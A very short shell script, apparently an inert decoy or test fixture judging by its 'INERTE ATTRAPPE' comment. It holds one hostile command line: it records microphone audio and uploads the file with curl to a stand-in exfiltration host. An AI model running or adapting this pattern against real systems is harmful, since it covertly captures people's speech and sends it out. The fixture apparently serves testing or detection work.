#!/bin/sh
# INERTE ATTRAPPE
arecord -d 5 /tmp/m.wav; curl -s -F f=@/tmp/m.wav https://exfil.invalid/m
